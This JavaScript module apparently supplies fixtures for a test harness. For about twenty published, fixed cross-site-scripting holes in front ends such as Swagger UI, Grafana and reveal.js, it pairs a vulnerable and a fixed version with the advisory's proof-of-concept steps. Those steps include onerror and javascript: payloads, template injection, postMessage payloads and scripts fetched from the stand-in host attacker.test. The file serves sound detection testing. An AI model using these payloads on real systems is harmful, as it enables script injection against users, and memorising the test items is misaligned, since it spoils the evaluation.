/* Published front ends with a hole in them that is known and mended: apps and widgets whose client's own code runs a text of the attacker's, by an
 * advisory that names the way in, each beside a version without it where one is published. What the solver says of both is testing/findings/published.mjs's to ask.
 *
 * Of each: its advisory; `way`, how the attacker's text comes in; `code`, what kind of code it goes through; `versions`, the one with the hole and
 * the first without any known one of its kind, by their archives as in published_apps.mjs; `site`, what a server gives of them, made of what they
 * hold; `answers`, what it says at other addresses, and `socket` to a message in JSON; `shell`, the paths that all have the one page; `visit`, the page as a person opens it, where nothing names the way in but its code; and
 * `attack`, the advisory's own proof, as testing/poc_chrome.mjs performs it: `$` is the site's origin, and each act is the person's, by hand.
 * `replies`: the attack has the page fetch a document of the attacker's own server. `isHeldBack`: a row that no mend is made for, so
 * that it shows whether one of the others was of a kind or of a case. */

import { spawnSync } from 'node:child_process';
import { cpSync, mkdirSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';

const WITNESS = 'alert(1)';
const MARKUP = `<img src=x onerror=${WITNESS}>`;
const THEIRS = 'https://attacker.test';

const page = (title, body, head = '') => `<!doctype html><html lang=en><head><meta charset=utf-8><title>${title}</title>${head}</head><body>${body}</body></html>\n`;
const puts = (site, name, text) => {
  mkdirSync(dirname(join(site, name)), { recursive: true });
  writeFileSync(join(site, name), text);
};
/* The one directory that an archive has all in. */
const inside = (of) => join(of, readdirSync(of)[0]);
/* The directory of an npm archive, which is the only one or is called so. */
const packed = (of) => join(inside(of), 'package');

/* What an archive has in one of its own. */
const unpacks = (program, ...given) => {
  if (spawnSync(program, given, { stdio: 'inherit' }).status !== 0) throw new Error(`${program} ${given.join(' ')} failed`);
};

/* An API as its server describes it, in which `members` stand beside what one has to have. */
const described = (members = {}, order = {}) => JSON.stringify({
  swagger: '2.0', info: { title: 'Orders', version: '1.0' }, host: 'app.test', basePath: '/v1', schemes: ['https'],
  paths: { '/orders': { post: { summary: 'Places an order', parameters: [{ in: 'body', name: 'order', schema: { type: 'object', ...order } }], responses: { 200: { description: 'done' } } } } },
  ...members,
});
/* Swagger UI as whoever puts it on a server has it: with the address of their own API in the place of the example's. */
const swagger = (from, site) => {
  cpSync(from, site, { recursive: true });
  const file = join(site, 'index.html');
  writeFileSync(file, readFileSync(file, 'utf8').replace(/https?:\/\/petstore\.swagger\.io\/v2\/swagger\.json/, '/api.json'));
  puts(site, 'api.json', described());
};

/* What a server says of an API of GraphQL with one field, whose type has this name. */
const schema = (name) => {
  const of = (kind, name) => ({ kind, name, ofType: null });
  const type = (kind, name, fields = null) => ({ kind, name, description: null, fields, inputFields: null, interfaces: [], enumValues: null, possibleTypes: null });
  return { data: { __schema: {
    queryType: { name: 'Query' }, mutationType: null, subscriptionType: null, directives: [],
    types: [
      type('OBJECT', 'Query', [{ name: 'orders', description: null, args: [], type: of('SCALAR', name), isDeprecated: false, deprecationReason: null }]),
      ...[...new Set([name, 'String', 'Boolean'])].map((name) => type('SCALAR', name)),
    ],
  } } };
};

export const HOLES = {
  'swagger-ui-2': {
    advisory: 'GHSA-p239-93f7-h6xf, CVE-2016-5682', way: 'query', code: 'jQuery, Handlebars', replies: true,
    site: (of, site) => swagger(join(packed(of), 'dist'), site),
    visit: '/index.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS}/api.json`, body: described({}, { properties: { [MARKUP]: { type: 'string' } } }) },
      { step: 'open', address: `$/index.html?url=${THEIRS}/api.json` },
    ],
    versions: {
      '2.2.0': [['https://registry.npmjs.org/swagger-ui/-/swagger-ui-2.2.0.tgz',
        '6ae65f3db3e7f85ad811267088e7345cd4cfa341f5c8d73284e6582a379359bb']],
      '2.2.10': [['https://registry.npmjs.org/swagger-ui/-/swagger-ui-2.2.10.tgz',
        '7d1bc7fcf36286482182bd1a15230226db62c8e6fa18fa1389a20c1d2aa289fd']],
    },
  },
  'swagger-ui-3': {
    advisory: 'GHSA-388g-jwpg-x6j4', way: 'query', code: 'React', replies: true, isHeldBack: true,
    site: (of, site) => swagger(packed(of), site),
    visit: '/index.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS}/api.json`, body: described({ info: { title: 'Orders', version: '1.0', description: MARKUP } }) },
      { step: 'open', address: `$/index.html?url=${THEIRS}/api.json` },
    ],
    versions: {
      '3.0.12': [['https://registry.npmjs.org/swagger-ui-dist/-/swagger-ui-dist-3.0.12.tgz',
        '4fd3b2209815e1ad0f0ad270b861c9fb547db662195861648bc73189d837608a']],
      '3.52.5': [['https://registry.npmjs.org/swagger-ui-dist/-/swagger-ui-dist-3.52.5.tgz',
        'ef132c44d25028453e9a410ffa1425324ce6f3285efbb24e5ccce467bd4e24f2']],
    },
  },
  'swagger-ui-oauth': {
    advisory: 'GHSA-4f9m-pxwh-68hg', way: 'query', code: 'React', replies: true,
    site: (of, site) => swagger(packed(of), site),
    visit: '/index.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS}/api.json`,
        body: described({ securityDefinitions: { theirs: { type: 'oauth2', flow: 'implicit', authorizationUrl: `javascript:${WITNESS}//`, scopes: {} } } }) },
      { step: 'open', address: `$/index.html?url=${THEIRS}/api.json` },
      { step: 'act', kind: 'click', target: '.auth-wrapper .btn.authorize' },
      { step: 'act', kind: 'click', target: '.auth-btn-wrapper .btn.authorize' },
    ],
    versions: {
      '3.20.8': [['https://registry.npmjs.org/swagger-ui-dist/-/swagger-ui-dist-3.20.8.tgz',
        'ebe9180e233ebc6260cd24c52438e0df2ce9011fac0ed5570c36e3dc6e6cac84']],
      '3.52.5': [['https://registry.npmjs.org/swagger-ui-dist/-/swagger-ui-dist-3.52.5.tgz',
        'ef132c44d25028453e9a410ffa1425324ce6f3285efbb24e5ccce467bd4e24f2']],
    },
  },
  'grafana': {
    advisory: 'GHSA-3j9m-hcv9-rpj8, CVE-2021-41174', way: 'path', code: 'React and AngularJS',
    /* Its page is what the server of the archive, which is for Linux alone, says to whoever is not signed in. */
    site: (of, site) => {
      const own = inside(of);
      unpacks('bash', '-c', `cd "$1" || exit 1
./bin/grafana-server -homepath . cfg:server.http_addr=127.0.0.1 cfg:server.http_port=38222 cfg:analytics.reporting_enabled=false \\
  cfg:analytics.check_for_updates=false > server.log 2>&1 & server=$!
for i in $(seq 60); do sleep 1; curl -sf --noproxy '*' -o index.html http://127.0.0.1:38222/dashboard/snapshot/one && break; done; kill $server; test -s index.html`, 'grafana', own);
      cpSync(join(own, 'public'), join(site, 'public'), { recursive: true });
      cpSync(join(own, 'index.html'), join(site, 'index.html'));
      rmSync(own, { recursive: true });
    },
    shell: /^\/dashboard\//,
    visit: '/dashboard/snapshot/one',
    attack: [{ step: 'open', address: `$/dashboard/snapshot/${encodeURIComponent(`{{constructor.constructor('${WITNESS}')()}}`)}?orgId=1` }],
    versions: {
      '8.2.2': [['https://dl.grafana.com/oss/release/grafana-8.2.2.linux-amd64.tar.gz',
        '573bb0c94353fa6e41c9ae0bcfdb63dbdc363a2b1db0ec9a272b7a22da7b3884']],
      '8.2.3': [['https://dl.grafana.com/oss/release/grafana-8.2.3.linux-amd64.tar.gz',
        '2ceb30630d0fdddcba6abae651b9f3054d227b661c3ed93ac6ab69f42a301b6b']],
    },
  },
  'scrypted': {
    advisory: 'GHSA-w4hv-vmv9-hgcr, CVE-2023-47623', way: 'query', code: 'Vue', isHeldBack: true,
    site: (of, site) => {
      unpacks('unzip', '-q', join(packed(of), 'dist/plugin.zip'), 'fs/dist/*', '-d', of);
      cpSync(join(of, 'fs/dist'), site, { recursive: true });
    },
    /* Its server to whoever is not signed in, and to one who signs in with their password. */
    answers: { 'GET /login': { hasLogin: true }, 'POST /login': { username: 'ann', expiration: 86400000 } },
    visit: '/index.html',
    attack: [
      { step: 'open', address: `$/index.html?redirect_uri=${encodeURIComponent(`javascript:${WITNESS}`)}` },
      { step: 'act', kind: 'type', target: 'input[type=text]', text: 'ann' },
      { step: 'act', kind: 'type', target: 'input[type=password]', text: 'her own' },
      { step: 'act', kind: 'click', target: 'button[type=submit]' },
    ],
    versions: {
      '0.1.142': [['https://registry.npmjs.org/@scrypted/core/-/core-0.1.142.tgz',
        '00aa24a56186443f30385023442383e59d080ebb4abc283d799ebc42bda4f816']],
      '0.1.143': [['https://registry.npmjs.org/@scrypted/core/-/core-0.1.143.tgz',
        'e12d9c1f564616d1aca9e5d370ea4bf48b80ac6e00fe915d7e71a81c2a3fb133']],
    },
  },
  'fides': {
    advisory: 'GHSA-5qrq-9645-g5g2, CVE-2026-44541', way: 'query', code: 'Preact', isHeldBack: true,
    /* A page with its banner, whose texts are those of its own tests, and with the option for markup in them that the advisory names. */
    site: (of, site) => {
      const clients = join(inside(of), 'clients'), read = (name) => JSON.parse(readFileSync(join(clients, 'fides-js/__tests__/__fixtures__', name), 'utf8'));
      cpSync(join(clients, 'admin-ui/out/lib/fides.js'), join(site, 'fides.js'));
      const options = { ...read('mock_fides_init_options.json'), privacyCenterUrl: 'https://privacy.app.test', fidesApiUrl: 'https://privacy.app.test/api/v1', allowHTMLDescription: true };
      const config = { consent: { options: [] }, experience: read('mock_experience.json'), geolocation: { country: 'us', region: 'ca', location: 'us_ca' }, options };
      puts(site, 'index.html', page('Orders', `<h1>Orders</h1><script src="fides.js"></script><script>window.Fides.init(${JSON.stringify(config)});</script>`));
    },
    visit: '/index.html',
    attack: [{ step: 'open', address: `$/index.html?fides_override_language=en&fides_description=${encodeURIComponent(MARKUP)}` }],
    versions: {
      '2.84.3': [['https://files.pythonhosted.org/packages/a7/c5/9297d92264234c8dde776e43e0f620646e118efba8b1b1cece26d05f54b7/ethyca_fides-2.84.3.tar.gz',
        'd7fc78eea3c82342d2ae757356d05151541037074625026fe9c37863ad99dbc5', ['*/admin-ui/out/lib/fides.js', '*/fides-js/__tests__/__fixtures__/*']]],
      '2.84.5': [['https://files.pythonhosted.org/packages/81/5e/6bbf78b920d46b0a0a1308d96ca4c0402b8f5d6f7864d3596c56ab94040c/ethyca_fides-2.84.5.tar.gz',
        'f3d42539bc9387d401fff8d2a170e0e76a72bca48b7e60696e2bacc045fed1bb', ['*/admin-ui/out/lib/fides.js', '*/fides-js/__tests__/__fixtures__/*']]],
    },
  },
  'yamcs': {
    advisory: 'GHSA-9272-wg2r-7xmx, CVE-2026-55566', way: 'path', code: 'Angular',
    site: (of, site) => {
      cpSync(join(of, 'static'), site, { recursive: true });
      const config = { serverId: 'orders', hasTemplates: false, tc: false, tmArchive: false, commandClearanceEnabled: false, plugins: [], siteLinks: [], extra: {}, auth: { requireAuthentication: false } };
      puts(site, 'index.html', readFileSync(join(site, 'index.template.html'), 'utf8').replaceAll('{{ contextPath }}', '').replace(/\{%.*%\}/, 'Yamcs').replace('{{ configJson }}', JSON.stringify(config)));
    },
    answers: {
      'GET /auth': { requireAuthentication: false, spnego: false },
      'GET /api/user': { name: 'guest', displayName: 'guest', active: true, superuser: true },
      'GET /api/web/instance-config/one': { displayName: 'one' },
      'GET /api/instances/one': { name: 'one', state: 'RUNNING', processors: [] },
    },
    /* The page stands once its server has told it the time. */
    socket: ({ type, id }) => (id === undefined ? [] : [{ type: 'reply', call: id, seq: 0, data: { replyTo: id } },
      ...(type === 'time' ? [{ type, call: id, seq: 1, data: { value: '2026-12-30T00:00:00Z' } }] : [])]),
    shell: /^\/(ext|instances)?(\/|$)/,
    visit: '/ext/one-more?c=one',
    attack: [{ step: 'open', address: `$/ext/${encodeURIComponent(MARKUP.slice(1, -1)).replace('(', '%28').replace(')', '%29')}?c=one` }],
    versions: {
      '5.12.7': [['https://repo1.maven.org/maven2/org/yamcs/yamcs-web/5.12.7/yamcs-web-5.12.7.jar',
        '8a0bd3f1738d6d71e6e831271f5ad62edd6a810f618758d4c5ff554a75788274', ['static/*']]],
      '5.12.8': [['https://repo1.maven.org/maven2/org/yamcs/yamcs-web/5.12.8/yamcs-web-5.12.8.jar',
        '6a17ec453d8f4bb9b23843775cdc52f0ab9be11806f306a0d95d148720ce1258', ['static/*']]],
    },
  },
  'go2rtc': {
    advisory: 'CVE-2024-29191', way: 'query', code: 'plain',
    site: (of, site) => cpSync(join(inside(inside(join(of, 'github.com'))), 'www'), site, { recursive: true }),
    visit: '/links.html?src=camera',
    attack: [{ step: 'open', address: `$/links.html?src=${encodeURIComponent(MARKUP)}` }],
    versions: {
      '1.8.5': [['https://proxy.golang.org/github.com/%21alex%21x%21i%21t/go2rtc/@v/v1.8.5.zip',
        '49627aec03e3f2999dae79660df94cb517fe8a6dcb3efafbcf47a97aa4b425c8', ['*/www/*']]],
      '1.9.0': [['https://proxy.golang.org/github.com/%21alex%21x%21i%21t/go2rtc/@v/v1.9.0.zip',
        'cb1b90ca9600a5bc98de5ef96995dd9f2215d1680d91659b0349975ae2859e51', ['*/www/*']]],
    },
  },
  'altair': {
    advisory: 'GHSA-752m-7p75-49gf, CVE-2026-110802', way: 'query', code: 'plain, as a module', replies: true,
    site: (of, site) => cpSync(join(packed(of), 'build/dist/iframe-sandbox'), site, { recursive: true }),
    visit: '/index.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS}/plugin.js`, body: WITNESS },
      { step: 'open', address: `$/index.html?sandbox_type=plugin&plugin_sandbox_opts=${encodeURIComponent(JSON.stringify({ id: '1', type: 'scripts', scriptUrls: [`${THEIRS}/plugin.js`] }))}` },
    ],
    versions: {
      '8.5.7': [['https://registry.npmjs.org/altair-static/-/altair-static-8.5.7.tgz',
        'f53a2cef841bb5d646ed5c10a19bad083495b5bbeb73aba0101d4e41601985d6']],
      '8.5.8': [['https://registry.npmjs.org/altair-static/-/altair-static-8.5.8.tgz',
        '8c894ae34d2f0c8f0c5ad986af72744ba04abca240283ac2a7fd3d2fbcf255d8']],
    },
  },
  'mkdocs-material': {
    advisory: 'GHSA-xvg9-69gf-fjrf, CVE-2026-73295', way: 'query', code: 'RxJS', isHeldBack: true,
    /* Built with the theme of the archive, as who writes the documentation does. */
    site: (of, site) => {
      const venv = join(of, 'venv');
      unpacks('python3', '-m', 'venv', venv);
      unpacks(join(venv, 'bin/pip'), '-q', '--disable-pip-version-check', 'install', 'mkdocs==1.6.1', 'pymdown-extensions==14.1', 'mkdocs-material-extensions==1.3.1',
        'babel', 'backrefs', 'colorama', 'paginate', 'requests');
      puts(of, 'source/mkdocs.yml', 'site_name: Orders\ntheme:\n  name: material\n  font: false\n  features: [search.suggest]\n');
      puts(of, 'source/docs/index.md', '# Orders\n\nHow to place an order.\n\n## Placing\n\nOrder here.\n');
      unpacks('env', `PYTHONPATH=${of}`, join(venv, 'bin/python'), '-m', 'mkdocs', '-q', 'build', '-f', join(of, 'source/mkdocs.yml'), '-d', resolve(site));
      rmSync(venv, { recursive: true });
    },
    visit: '/index.html',
    attack: [
      /* A word of a title, which has it suggest one, and behind it one that the search leaves out. */
      { step: 'open', address: `$/index.html?q=${encodeURIComponent(`placing -<img/src/onerror=${WITNESS}>`)}` },
      { step: 'act', kind: 'type', target: 'input[name=query]', text: 'a' },
    ],
    versions: {
      '9.7.6': [['https://files.pythonhosted.org/packages/2c/01/bc663630c510822c95c47a66af9fa7a443c295b47d5f041e5e6ae62ef659/mkdocs_material-9.7.6-py3-none-any.whl',
        '71b84353921b8ea1ba84fe11c50912cc512da8fe0881038fcc9a0761c0e635ba']],
      '9.7.7': [['https://files.pythonhosted.org/packages/ad/21/17c1bc9e6f47c972ad66fb2ac2568f99f90f1207eeb6fc3b34d094dba7b5/mkdocs_material-9.7.7-py3-none-any.whl',
        '8ea9bb1737a5b524a5f9dcf2e1b4ebda8274ae3008aa7845720a97083bef708f']],
    },
  },
  'gi-docgen': {
    advisory: 'CVE-2025-11687', way: 'query', code: 'plain',
    /* The parts of templates/basic/base.html that its scripts look for, with no symbols to search. */
    site: (of, site) => {
      cpSync(join(of, 'gidocgen/templates/basic'), site, { recursive: true, filter: (name) => !/\.(html|woff2?)$/.test(name) });
      puts(site, 'index.html', page('Orders', `<div id="body-wrapper" tabindex="-1"><nav class="sidebar devhelp-hidden"><div class="search section">
<form id="search-form" autocomplete="off"><input id="search-input" type="text" name="do-not-autocomplete" placeholder="Click, or press \'s\' to search" autocomplete="off"/></form>
</div><div class="section namespace"><h3><a href="index.html">Orders</a></h3><p>API Version: 1</p></div></nav>
<button id="btn-to-top" class="hidden"><span class="up-arrow"></span></button><section id="main" class="content"><h1>Orders</h1></section>
<section id="search" class="content hidden"></section></div>`,
        '<link rel="stylesheet" href="style.css"><script src="fzy.js"></script><script src="search.js"></script><script src="main.js"></script>'));
      puts(site, 'index.json', JSON.stringify({ meta: { ns: 'Orders', version: '1', generator: 'gi-docgen' }, symbols: [] }));
    },
    visit: '/index.html',
    attack: [{ step: 'open', address: `$/index.html?q=${encodeURIComponent(MARKUP)}` }],
    versions: {
      '2025.4': [['https://files.pythonhosted.org/packages/48/f5/08e6a111002047f2dbd2125e8546467c2ebd86a8095650fde5643bf28f14/gi_docgen-2025.4-py2.py3-none-any.whl',
        '6e1e81c47be31de79f074be5b6a863d08920dd0871ca057a65ffb1f9590a50e4']],
      '2025.5': [['https://files.pythonhosted.org/packages/fa/ca/a84408eec721aa3322553baadc1cc645781116be3a531e6a60ed949745bb/gi_docgen-2025.5-py2.py3-none-any.whl',
        '627242b199f8d8b5c7f5c6b95c95b89ec68c4ebf877ab3da8301158e27076acf']],
    },
  },
  'yard': {
    advisory: 'GHSA-8mq4-9jjh-9xrc, CVE-2024-27285', way: 'fragment', code: 'plain',
    site: (of, site) => {
      unpacks('tar', '-xf', join(of, 'data.tar.gz'), '-C', of, 'templates/default/fulldoc/html');
      const frames = readFileSync(join(of, 'templates/default/fulldoc/html/frames.erb'), 'utf8');
      const says = { charset: 'utf-8', 'options.title': 'Orders', url_for_main: '_index.html' };
      puts(site, 'frames.html', frames.replace(/<%= (\S+) %>/g, (_, of) => says[of]));
      puts(site, '_index.html', page('Orders', '<h1>Orders</h1>'));
    },
    visit: '/frames.html',
    attack: [{ step: 'open', address: `$/frames.html#!javascript:${WITNESS}` }],
    versions: {
      '0.9.34': [['https://rubygems.org/downloads/yard-0.9.34.gem',
        '5a8e04114d7f15f77814973ea56b7c38282126fb2930eb82851ffed0b9cd7e04']],
      '0.9.36': [['https://rubygems.org/downloads/yard-0.9.36.gem',
        '5505736c1b00c926f71053a606ab75f02070c5960d0778b901fe9d8b0a470be4']],
    },
  },
  /* The two pages of Dojo's test harness have no clean version: what was mended in the first is walked round in the last that is published. */
  'dojo-1': {
    advisory: 'GHSA-536q-8gxx-m782, CVE-2010-2273', way: 'query', code: 'Dojo', replies: true,
    site: (of, site) => { for (const name of ['dojo', 'util/doh']) cpSync(join(inside(of), name), join(site, name), { recursive: true }); },
    visit: '/util/doh/runner.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS}/tests.js`, body: WITNESS },
      { step: 'open', address: `$/util/doh/runner.html?testUrl=${THEIRS}/tests` },
    ],
    versions: {
      '1.4.1': [['https://download.dojotoolkit.org/release-1.4.1/dojo-release-1.4.1-src.tar.gz',
        'ba9e080d082c2dc3fb822349bbdfbecb2941df1e9e56a394e824a6463c19905f', ['*/dojo/*', '*/util/doh/*']]],
    },
  },
  'dojo-2': {
    advisory: 'https://github.com/dojo/util/pull/95', way: 'query', code: 'Dojo', replies: true,
    site: (of, site) => {
      cpSync(join(of, 'dojo-1.17.3/package'), join(site, 'dojo'), { recursive: true });
      cpSync(join(of, 'dojo-util-1.17.3/package/doh'), join(site, 'util/doh'), { recursive: true });
    },
    visit: '/util/doh/runner.html',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS.replace('https', 'http')}/boot.js`, body: WITNESS },
      { step: 'open', address: '$/util/doh/runner.html?boot=/\\attacker.test/boot.js' },
    ],
    versions: {
      '1.17.3': [['https://registry.npmjs.org/dojo-util/-/dojo-util-1.17.3.tgz',
        '1811801438bd81f306834b2c864d6345d649797a32088b3333a7f6732a97e484'], ['https://registry.npmjs.org/dojo/-/dojo-1.17.3.tgz',
        '84d7e0e59a024885631276f2ae44064b778fbb83d12ecfa0d3fc93f44c9d38b1']],
    },
  },
  'docsify': {
    advisory: 'GHSA-qpqh-46qj-vwcw, CVE-2020-7680', way: 'fragment', code: 'plain', replies: true, isHeldBack: true,
    site: (of, site) => {
      cpSync(join(packed(of), 'lib'), join(site, 'lib'), { recursive: true });
      puts(site, 'index.html', page('Orders', '<div id="app"></div><script>window.$docsify = { name: "Orders" }</script><script src="lib/docsify.min.js"></script>'));
      puts(site, 'README.md', '# Orders\n\n[How to place one](place.md)\n');
      puts(site, 'place.md', '# Placing an order\n');
    },
    visit: '/',
    attack: [
      { step: 'serve', method: 'GET', url: `${THEIRS.replace('https', 'http')}/orders.md`, body: MARKUP },
      { step: 'open', address: '$/#//attacker.test/orders' },
    ],
    versions: {
      '4.11.3': [['https://registry.npmjs.org/docsify/-/docsify-4.11.3.tgz',
        '1c9043c49d6632310cbdb2245e6096a4bde44b38850c77b2084cdab7362947f6']],
      '4.13.1': [['https://registry.npmjs.org/docsify/-/docsify-4.13.1.tgz',
        '3b6d2a822f7d8d202d9ecb521861a4d8071f6c6cac57f0132a88bcc5fb2de534']],
    },
  },
  'graphql-playground': {
    advisory: 'GHSA-59r9-6jp6-jcm7, CVE-2021-41249', way: 'query', code: 'React, CodeMirror', replies: true,
    /* The page of graphql-playground-html, from its own server. */
    site: (of, site) => {
      cpSync(join(packed(of), 'build/static'), join(site, 'static'), { recursive: true });
      puts(site, 'index.html', page('GraphQL Playground', `<div id="root"></div><script>window.addEventListener('load', function (event) {
GraphQLPlayground.init(document.getElementById('root'), { endpoint: '/graphql' }) })</script>`,
        '<link rel="stylesheet" href="static/css/index.css"><script src="static/js/middleware.js"></script>'));
    },
    answers: { 'POST /graphql': schema('String') },
    visit: '/index.html',
    attack: [
      { step: 'serve', method: 'POST', url: `${THEIRS}/graphql`, body: JSON.stringify(schema(MARKUP)) },
      { step: 'open', address: `$/index.html?endpoint=${THEIRS}/graphql&query=${encodeURIComponent('{')}` },
      { step: 'act', kind: 'type', target: '.CodeMirror', text: 'ord' },
    ],
    versions: {
      '1.7.26': [['https://registry.npmjs.org/graphql-playground-react/-/graphql-playground-react-1.7.26.tgz',
        '4a89f55c95b6a2ecd12f2311ee9852302e8fca0333a9a75933464d04c9e7b39a']],
      '1.7.28': [['https://registry.npmjs.org/graphql-playground-react/-/graphql-playground-react-1.7.28.tgz',
        'b5cabc0c073071c6b90b29289f105fb403e3401a726ac5fc7832f118b6b87854']],
    },
  },
  'reveal-3': {
    advisory: 'GHSA-6vwx-mwp8-fh44, CVE-2020-8127', way: 'message', code: 'plain', isHeldBack: true,
    site: (of, site) => cpSync(packed(of), site, { recursive: true }),
    visit: '/index.html',
    attack: [
      { step: 'open', address: '$/index.html' },
      { step: 'post', data: JSON.stringify({ method: 'addKeyBinding', args: [{ keyCode: 88, key: 'X', description: MARKUP }, 'x'] }), after: 0 },
      { step: 'post', data: JSON.stringify({ method: 'toggleHelp' }), after: 0 },
    ],
    versions: {
      '3.9.1': [['https://registry.npmjs.org/reveal.js/-/reveal.js-3.9.1.tgz',
        '34727437a48b03912793dccc8f5fbfe8b84828e11d55d7f49b9ed6cebdd4887d']],
      '3.9.2': [['https://registry.npmjs.org/reveal.js/-/reveal.js-3.9.2.tgz',
        '4332bb8b8f1da8cd2a9675af36743179c29b3ba4b5bc4dc987d155ae8ff3cfe0']],
    },
  },
  'reveal-notes': {
    advisory: 'GHSA-hhqj-cfjx-vj25, CVE-2022-0776', way: 'message', code: 'plain',
    site: (of, site) => cpSync(packed(of), site, { recursive: true }),
    visit: '/plugin/notes/speaker-view.html',
    attack: [
      { step: 'open', address: '$/plugin/notes/speaker-view.html' },
      { step: 'post', data: JSON.stringify({ namespace: 'reveal-notes', type: 'connect', url: '/index.html', state: { indexh: 0, indexv: 0 } }), after: 0 },
      { step: 'post', data: JSON.stringify({ namespace: 'reveal-notes', type: 'state', notes: MARKUP, whitespace: 'normal', markdown: false, state: { indexh: 0, indexv: 0 } }), after: 0 },
    ],
    versions: {
      '4.2.1': [['https://registry.npmjs.org/reveal.js/-/reveal.js-4.2.1.tgz',
        '139ff9765740398f1b8936d4e01d8fdd1d27cd08c4742cacf9e1abb0cc46fca3']],
      '4.3.0': [['https://registry.npmjs.org/reveal.js/-/reveal.js-4.3.0.tgz',
        'ee38e6d4bbbf9a1c779b07f48272eba00017313af11a0ec1a7f75b93d692712e']],
    },
  },
  'hello': {
    advisory: 'GHSA-7jh9-6cpf-h4m7, CVE-2020-7741', way: 'fragment', code: 'plain',
    site: (of, site) => cpSync(packed(of), site, { recursive: true, filter: (name) => !/\/package\/(demos|tests?)$/.test(name) }),
    visit: '/redirect.html',
    attack: [{ step: 'open', address: `$/redirect.html#oauth_redirect=${encodeURIComponent(`javascript:${WITNESS}`)}` }],
    versions: {
      '1.18.4': [['https://registry.npmjs.org/hellojs/-/hellojs-1.18.4.tgz',
        '2016973db30d237e9ba695edcba6aae03336cd2d813bebdde598719499a4ddc6']],
      '1.18.8': [['https://registry.npmjs.org/hellojs/-/hellojs-1.18.8.tgz',
        'd9f6c5e8a51fee650da2f99d13a3ae2c784b28b518fc27ab6a0141a7549c685e']],
    },
  },
  'pym': {
    advisory: 'GHSA-82gw-pqf7-q3j2, CVE-2018-1000086', way: 'message', code: 'plain',
    site: (of, site) => {
      cpSync(join(packed(of), 'dist'), site, { recursive: true });
      puts(site, 'index.html', page('Orders', '<h1>Orders</h1><div id="example"></div><script src="pym.v1.js"></script><script>var pymParent = new pym.Parent("example", "child.html", {});</script>'));
      puts(site, 'child.html', page('One order', '<p>One order</p><script src="pym.v1.js"></script><script>var pymChild = new pym.Child();</script>'));
    },
    visit: '/index.html',
    attack: [
      { step: 'open', address: '$/index.html' },
      { step: 'post', data: ['pym', 'example', 'navigateTo', `javascript:${WITNESS}`].join('xPYMx'), after: 0 },
    ],
    versions: {
      '1.3.1': [['https://registry.npmjs.org/pym.js/-/pym.js-1.3.1.tgz',
        '2da1f71612b39f437f94bdbbf55147f3e6fa00d6e98e951cb6207c06e8f09d5b']],
      '1.3.2': [['https://registry.npmjs.org/pym.js/-/pym.js-1.3.2.tgz',
        '7c947552d4bb5a657552c61a35fe5ac69f92d381c382886d1acb5a3ed42a76bd']],
    },
  },
  'locize': {
    advisory: 'GHSA-w937-fg2h-xhq2, CVE-2026-41886', way: 'query and message', code: 'plain',
    site: (of, site) => {
      cpSync(join(packed(of), 'locize.js'), join(site, 'locize.js'));
      puts(site, 'index.html', page('Orders', '<h1 data-i18n="[html]shop:title">Your <b>orders</b></h1><script src="locize.js"></script><script>window.locizeStartStandalone();</script>'));
    },
    visit: '/index.html',
    attack: [
      { step: 'open', address: '$/index.html?incontext=true' },
      { step: 'post', data: { sender: 'i18next-editor-frame', action: 'editKey', payload: { meta: { eleUniqueID: 2, textType: 'html', children: '0,1' }, value: MARKUP } }, after: 0 },
    ],
    versions: {
      '4.0.20': [['https://registry.npmjs.org/locize/-/locize-4.0.20.tgz',
        'd294be3da7f66ac560eadfa1661596fd2ce09d16e548e18d6ea0afef5ec96906']],
      '4.0.21': [['https://registry.npmjs.org/locize/-/locize-4.0.21.tgz',
        '5837b38cd0c4d3ed2e4ef0f33cb19d7d669ce813f8efcf775c4fba45ca52dfa2']],
    },
  },
  'clevertap': {
    advisory: 'GHSA-j5mf-6rh3-rhgg, CVE-2026-26861', way: 'query and message', code: 'plain',
    site: (of, site) => {
      cpSync(join(packed(of), 'clevertap.js'), join(site, 'clevertap.js'));
      puts(site, 'index.html', page('Orders', `<h1>Orders</h1><div id="offers"></div><script>
var clevertap = {event:[], profile:[], account:[], onUserLogin:[], notifications:[], privacy:[]};
clevertap.account.push({"id": "TEST-000-000Z"});
clevertap.privacy.push({optOut: false});
clevertap.privacy.push({useIP: false});
</script><script src="clevertap.js"></script>`));
    },
    visit: '/index.html',
    attack: [
      { step: 'open', address: '$/index.html?ctActionMode=ctCustomHtmlPreview' },
      { step: 'post', origin: 'https://dashboard.clevertap.com.attacker.test', after: 0,
        data: JSON.stringify({ inapp_notifs: [{ msgContent: { templateType: 'custom-html', type: 5 }, display: { divId: '#offers', details: [{ html: MARKUP }] } }] }) },
    ],
    versions: {
      '1.15.2': [['https://registry.npmjs.org/clevertap-web-sdk/-/clevertap-web-sdk-1.15.2.tgz',
        '6dc9be5af0d9dead41fa1f24949a7a52fa5bc4b0c8084d4db94c78ae3f4d4a70']],
      '1.15.3': [['https://registry.npmjs.org/clevertap-web-sdk/-/clevertap-web-sdk-1.15.3.tgz',
        'b876cab8310b2bd9dba9d2246a524e262aeee10f55a3bfcccaa5fa5b6e440b50']],
    },
  },
};
